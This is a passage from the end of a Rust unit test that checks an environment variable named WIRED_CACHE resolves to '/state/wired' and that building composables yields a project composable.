            .map(|pv| (pv.var().name(), pv.var().value()))
            .collect();
        assert_eq!(vars, [("WIRED_CACHE", "/state/wired")]);

        let (project_composable, _) = build_composables(
            &path,
            &declared,
            &resolution,
            &WireContribution::default(),
            true,
        )
        .unwrap();
        assert!(project_composable.is_some());
    }
}
